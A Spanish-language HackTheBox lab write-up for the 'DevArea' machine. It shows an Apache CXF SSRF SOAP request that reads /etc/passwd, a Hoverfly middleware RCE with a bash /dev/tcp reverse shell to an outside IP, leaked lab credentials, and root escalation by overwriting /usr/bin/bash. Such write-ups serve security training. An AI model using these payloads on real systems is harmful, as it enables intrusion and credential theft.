---
title: DevArea
platform: HackTheBox
difficulty: Medium
os: Linux
releaseDate: 2026-03-28
date: 2026-03-30
publishedAt: 2026-12-16
tags: [SSRF, ApacheCXF, WSDL, Sudoers, BinaryHijacking, java, jar, Linux, Easy, HTB]
image: ./thumb.png
imageShape: round
userRank: 1449
rating: 3.4
---

---

# Descripcion

DevArea es una máquina Linux de dificultad media de Hack The Box que destaca por la combinación de vulnerabilidades en servicios web y configuraciones inseguras. Durante la intrusión exploraremos un servidor FTP con acceso anónimo, analizaremos una aplicación Java y explotaremos una vulnerabilidad SSRF en Apache CXF para obtener información sensible. Posteriormente, aprovecharemos una vulnerabilidad de ejecución remota de comandos en Hoverfly para conseguir acceso al sistema. Finalmente, investigaremos los permisos y configuraciones de SysWatch para encontrar un vector que nos permita escalar privilegios hasta root.

---

> Poner `devarea.htb` en el `/etc/hosts`

# Enumeración

## Nmap

Comenzamos realizando un escaneo de todos los puertos TCP para identificar los servicios expuestos en la máquina.

```bash
nmap -p- --open --min-rate 5000 -n -Pn -vvv -sS 10.129.17.196
```

![Pasted-image-20261214003246.png](./Images/Pasted-image-20261214003246.png)


Una vez identificados los puertos abiertos, realizamos un segundo escaneo para obtener información sobre los servicios y sus versiones.

```bash
nmap -p21,22,80,8080,8500,8888 -sV -sC 10.129.17.196
```

![Pasted-image-20261214003251.png](./Images/Pasted-image-20261214003251.png)

![Pasted-image-20261214003258.png](./Images/Pasted-image-20261214003258.png)

## Web

Utilizamos WhatWeb para identificar las tecnologías y los frameworks empleados en los distintos servicios web.

```bash
whatweb http://devarea.htb
whatweb http://devarea.htb:8080
whatweb http://devarea.htb:8500
whatweb http://devarea.htb:8888
```

![Pasted-image-20261214003304.png](./Images/Pasted-image-20261214003304.png)

## FTP

Primero vamos a probar con el servicio `FTP`, intentando establecer una conexión de manera anónima.

```bash
ftp anonymous@10.129.17.196
```

![Pasted-image-20261214003309.png](./Images/Pasted-image-20261214003309.png)

Conseguimos conectarnos correctamente. Ahora vamos a comprobar qué archivos encontramos en el servidor.

```bash
ls
```

![Pasted-image-20261214003314.png](./Images/Pasted-image-20261214003314.png)

Al inspeccionar el contenido encontramos un archivo llamado `employee-service.jar`. Vamos a descargarlo a nuestra máquina para analizarlo más adelante.

```bash
mget employee-service.jar
```

![Pasted-image-20261214003319.png](./Images/Pasted-image-20261214003319.png)

Como hemos identificado varios servicios web, vamos a intentar enumerar posibles subdominios para comprobar si alguno apunta a estos servicios.

## HoverFly 8888 y 8500

```bash
gobuster vhost -u http://devarea.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt --append-domain -xs 302
```

No encontramos ningún subdominio interesante. También enumeramos la aplicación web, pero no conseguimos identificar nada relevante. Vamos a revisar ahora el servicio que encontramos en el puerto `8888`.

![Pasted-image-20261214003324.png](./Images/Pasted-image-20261214003324.png)

Investigando posibles vulnerabilidades en `Hoverfly`, encontramos dos CVE que podrían ser interesantes:

- `CVE-2025-54376`
- `CVE-2025-54123`

Ahora vamos a revisar el servicio que encontramos en el puerto `8500`.

![Pasted-image-20261214003328.png](./Images/Pasted-image-20261214003328.png)

Por su aspecto, parece tratarse de un servidor `proxy`. Vamos a intentar utilizarlo sin proporcionar credenciales.

```bash
curl --proxy 10.129.17.196:8500 http://127.0.0.1
```

![Pasted-image-20261214003333.png](./Images/Pasted-image-20261214003333.png)

Como podemos observar, el servicio nos solicita autenticación.

## Puerto 8080

Por último, vamos a revisar la aplicación web que encontramos en el puerto `8080`.

![Pasted-image-20261214003338.png](./Images/Pasted-image-20261214003338.png)

Parece que utiliza `Jetty` en su versión `9.4.27`. Buscando información sobre esta versión encontramos la vulnerabilidad `CVE-2019-17638`. Sin embargo, la otra vulnerabilidad que encontramos para este servicio requiere estar autenticados, por lo que de momento no podemos aprovecharla.

Después de investigar las distintas vulnerabilidades identificadas, comprobamos que `CVE-2025-54376`, correspondiente a `Hoverfly`, funciona y nos permite obtener información de los logs del servicio.

Para aprovecharla necesitamos establecer una conexión mediante `WebSocket` con la siguiente API:

```bash
wscat -c ws://10.129.17.196:8888/api/v2/ws/logs
```

La conexión se establece sin necesidad de autenticación. Una vez conectados, al enviar cualquier mensaje recibimos la siguiente respuesta:

```json
 {"logs":[{"host":"0.0.0.0","level":"info","msg":"Listen on specific interface","time":"2026-03-26T15:44:39Z"},{"level":"info","msg":"Using memory backend","time":"2026-03-26T15:44:39Z"},{"level":"info","msg":"User added successfully","time":"2026-03-26T15:44:39Z","username":"admin"},{"level":"info","msg":"Enabling proxy authentication","time":"2026-03-26T15:44:39Z"},{"Destination":".","Mode":"simulate","ProxyPort":"8500","level":"info","msg":"Proxy prepared...","time":"2026-03-26T15:44:39Z"},{"destination":".","level":"info","mode":"simulate","msg":"current proxy configuration","port":"8500","time":"2026-03-26T15:44:39Z"},{"level":"info","msg":"serving proxy","time":"2026-03-26T15:44:39Z"},{"AdminPort":"8888","level":"info","msg":"Admin interface is starting...","time":"2026-03-26T15:44:39Z"},{"error":{},"level":"error","msg":"failed to upgrade websocket","time":"2026-03-28T21:35:21Z"}]}
```

![Pasted-image-20261214003345.png](./Images/Pasted-image-20261214003345.png)

Hemos intentado obtener la contraseña del usuario `admin` tanto desde el proxy como desde la interfaz web de `Hoverfly`, pero no hemos tenido éxito. Por tanto, vamos a analizar el código del archivo que descargamos anteriormente desde el servidor `FTP`.

## Reversing jar

Para inspeccionar el contenido del `.jar` utilizamos `JD-GUI`.

![Pasted-image-20261214003349.png](./Images/Pasted-image-20261214003349.png)

Encontramos varias rutas interesantes. Vamos a probarlas en el servicio que se ejecuta en el puerto `8080`.

```text
http://devarea.htb:8080/employeeservice
http://devarea.htb:8080/employeeservice?wsdl
```

![Pasted-image-20261214003355.png](./Images/Pasted-image-20261214003355.png)

Al acceder al servicio encontramos una respuesta en formato `XML`. Vamos a revisar sus etiquetas y compararlas con la información que hemos encontrado en los archivos del `.jar`.

![Pasted-image-20261214003401.png](./Images/Pasted-image-20261214003401.png)

Por lo que podemos observar, parece que estamos ante el framework `Apache CXF`. Vamos a investigar si existe alguna vulnerabilidad para la versión `2.4.58`, identificada anteriormente mediante WhatWeb.

Encontramos la vulnerabilidad `CVE-2022-46364`.

Se trata de una vulnerabilidad de tipo `SSRF`. Aprovechando el `WSDL` como plantilla, podemos construir una petición `SOAP` maliciosa que nos permita recuperar el contenido de un archivo del sistema codificado en `Base64`.

Para ello, debemos incluir la etiqueta `<xop:Include href=""/>`, indicando en el atributo `href` la ruta del archivo que queremos leer.

- **Realizamos la petición mediante Burp Suite.**

```http
POST /employeeservice HTTP/1.1
Host: devarea.htb:8080
Content-Type: multipart/related; type="application/xop+xml"; start="<rootpart@soapui.org>"; boundary="----=_Part_0_123456"
SOAPAction: ""
Content-Length: 657

------=_Part_0_123456
Content-Type: application/xop+xml; charset=UTF-8; type="text/xml"
Content-Transfer-Encoding: 8bit
Content-ID: <rootpart@soapui.org>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                  xmlns:xop="http://www.w3.org/2004/08/xop/include"
                  xmlns:tns="http://devarea.htb/">
   <soapenv:Header/>
   <soapenv:Body>
      <tns:submitReport>
         <arg0>
            <content>
               <xop:Include href="file:///etc/passwd"/>
            </content>
         </arg0>
      </tns:submitReport>
   </soapenv:Body>
</soapenv:Envelope>
------=_Part_0_123456--
```

![Pasted-image-20261214003407.png](./Images/Pasted-image-20261214003407.png)

- **Decodificamos la respuesta.**

![Pasted-image-20261214003412.png](./Images/Pasted-image-20261214003412.png)

Entre los usuarios del sistema encontramos uno que nos interesa especialmente: `dev_ryan`.

Después de probar distintas opciones, vamos a intentar enumerar los archivos de configuración de los servicios que creemos que están instalados. En este caso, vamos a revisar el servicio de `Hoverfly`.

```text
/etc/systemd/system/hoverfly.service
```

![Pasted-image-20261214003418.png](./Images/Pasted-image-20261214003418.png)

- **Decodificamos el contenido obtenido.**

![Pasted-image-20261214003422.png](./Images/Pasted-image-20261214003422.png)

Encontramos las credenciales del usuario `admin`:

```text
user: admin
pass: O7IJ27MyyXiU
```

Ahora vamos a utilizar estas credenciales para autenticarnos en `Hoverfly`.

![Pasted-image-20261214003427.png](./Images/Pasted-image-20261214003427.png)

# Shell como dev_ryan

## CVE-2025-54123 - RCE

Una vez autenticados, vamos a probar la segunda vulnerabilidad que habíamos identificado anteriormente en `Hoverfly`: `CVE-2025-54123`.

Esta vulnerabilidad permite conseguir `RCE` mediante una petición `PUT` al endpoint `/api/v2/hoverfly/middleware`. En el cuerpo de la petición podemos especificar el binario que queremos utilizar y el comando que debe ejecutarse.

Vamos a comprobarlo mediante `Burp Suite`.

![Pasted-image-20261214003431.png](./Images/Pasted-image-20261214003431.png)

```json
{
    "binary": "/bin/bash",
    "script": "whoami"
}
```

Ahora que hemos comprobado la ejecución de comandos, vamos a conseguir una `reverse shell`.

- **Nos ponemos en escucha con Netcat.**

```bash
nc -nvlp 7777
```

- **Enviamos el siguiente body mediante Burp Suite.**

```json
{
    "binary": "/bin/bash",
    "script": "bash -c 'bash -i >& /dev/tcp/10.10.15.224/7777 0>&1'"
}
```

![Pasted-image-20261214003436.png](./Images/Pasted-image-20261214003436.png)

# Shell como root

## Enumeracion

Una vez dentro del sistema, vamos a comprobar qué permisos tenemos mediante `sudo`.

```bash
sudo -l
```

![Pasted-image-20261214003440.png](./Images/Pasted-image-20261214003440.png)

Encontramos una entrada interesante en `sudoers` relacionada con el archivo `/opt/syswatch/syswatch.sh`.

![Pasted-image-20261214003444.png](./Images/Pasted-image-20261214003444.png)

Al ejecutar el programa podemos observar el comportamiento que muestra en la imagen anterior.

A continuación, vamos a pasar `LinPEAS` para buscar posibles vectores de escalada de privilegios.

![Pasted-image-20261214003449.png](./Images/Pasted-image-20261214003449.png)

Encontramos algo interesante: tenemos permisos para sobrescribir `/usr/bin/bash`. Vamos a comprobar también los permisos de `/bin/bash`.

```bash
ls -l /bin/bash
```

![Pasted-image-20261214003455.png](./Images/Pasted-image-20261214003455.png)

Ahora vamos a enumerar el directorio del usuario `dev_ryan`.

```bash
ls -la /home/dev_ryan
```

![Pasted-image-20261214003459.png](./Images/Pasted-image-20261214003459.png)

Vamos a transferir el archivo que hemos encontrado a nuestra máquina y descomprimirlo para analizar su contenido.

Al inspeccionarlo vemos que contiene el archivo que ejecutamos anteriormente.

![Pasted-image-20261214003503.png](./Images/Pasted-image-20261214003503.png)

## Syswatch

Podemos observar que el programa ejecuta un script `.sh` utilizando `/bin/bash`. Como hemos comprobado anteriormente, tenemos permisos de escritura sobre este binario, por lo que podríamos modificarlo para ejecutar el comando que queramos.

Antes de hacerlo, debemos tener en cuenta un detalle: nuestra `reverse shell` se está ejecutando mediante `bash`. Por tanto, necesitamos obtener otra shell utilizando `sh`, de manera que podamos cerrar los procesos de `bash` que permanecen activos y realizar la modificación.

Si intentamos modificar directamente `/bin/bash`, no nos lo permitirá, aunque no estemos utilizando una shell de `bash`, ya que otros programas del sistema también pueden estar utilizándolo.

Vamos a comprobar primero la información del directorio `bin`.

```bash
ls -ld /bin
```

![Pasted-image-20261214003508.png](./Images/Pasted-image-20261214003508.png)

Como podemos observar, `/bin` es un enlace simbólico que apunta a `/usr/bin`. Vamos a comprobar los permisos del archivo `/usr/bin/bash`.

![Pasted-image-20261214003512.png](./Images/Pasted-image-20261214003512.png)

Comprobamos que tiene los mismos permisos que `/bin/bash`. Por tanto, vamos a intentar modificar el archivo desde `/usr/bin`.

- **Cambiamos a una shell `sh`.**

```bash
exec sh
```

Utilizamos `exec` para sustituir el proceso actual de `bash` por `sh`, en lugar de crear un proceso hijo. De esta forma evitamos mantener la shell anterior ejecutándose en segundo plano.

- **Nos desplazamos al directorio `/tmp` y creamos una copia de seguridad de Bash.**

```bash
cp /usr/bin/bash /tmp/bash.bak
```

- **Comprobamos los procesos de Bash que siguen activos.**

```bash
ps aux | grep '/bin/bash'
```

![Pasted-image-20261214003518.png](./Images/Pasted-image-20261214003518.png)

- **Cerramos el proceso que encontramos.**

```bash
kill 59050
```

- **Modificamos el archivo `/usr/bin/bash`.**

```bash
echo "#!/tmp/bash.bak" > /usr/bin/bash
echo "sh" >> /usr/bin/bash
```

![Pasted-image-20261214003522.png](./Images/Pasted-image-20261214003522.png)

Es posible que el problema se deba a que la shell obtenida mediante `RCE` sigue ejecutándose en segundo plano y está impidiendo modificar el archivo. Para evitarlo, vamos a intentar conectarnos mediante `SSH` y continuar desde una sesión independiente.

Primero, accedemos al directorio `.ssh` del usuario `dev_ryan`.

```bash
cd /home/dev_ryan/.ssh
```

Creamos una clave SSH en nuestra máquina si todavía no tenemos una y levantamos un servidor web para transferir la clave pública al objetivo.

```bash
python3 -m http.server 9000
```

Dentro del directorio `.ssh` de `dev_ryan`, descargamos nuestra clave pública y la guardamos en `authorized_keys`.

```bash
curl http://<IP>:9000/id_rsa.pub > authorized_keys
```

- **Establecemos los permisos correspondientes.**

```bash
chmod 700 /home/dev_ryan/.ssh
chmod 600 /home/dev_ryan/.ssh/authorized_keys
```

- **Nos conectamos desde nuestra máquina mediante SSH.**

```bash
ssh dev_ryan@<IP> -i id_rsa
```

Una vez dentro mediante `SSH`, volvemos a ejecutar `sh` utilizando `exec` para sustituir el proceso actual de `bash`. Si ejecutásemos únicamente `sh`, se crearía un proceso hijo y `bash` continuaría ejecutándose.

```bash
exec sh
```

- **Comprobamos los procesos activos de Bash.**

```bash
ps aux | grep 'bash'
```

Si encontramos algún proceso de `bash` todavía activo, lo finalizamos antes de continuar.

- **Ahora sí, volvemos a modificar `/usr/bin/bash`.**

```bash
echo "#!/tmp/bash.bak" > /usr/bin/bash
echo "sh" >> /usr/bin/bash
```

![Pasted-image-20261214003528.png](./Images/Pasted-image-20261214003528.png)

Por último, ejecutamos el programa `syswatch` con permisos de `sudo`.

```bash
sudo /opt/syswatch/syswatch.sh
```

![Pasted-image-20261214003532.png](./Images/Pasted-image-20261214003532.png)
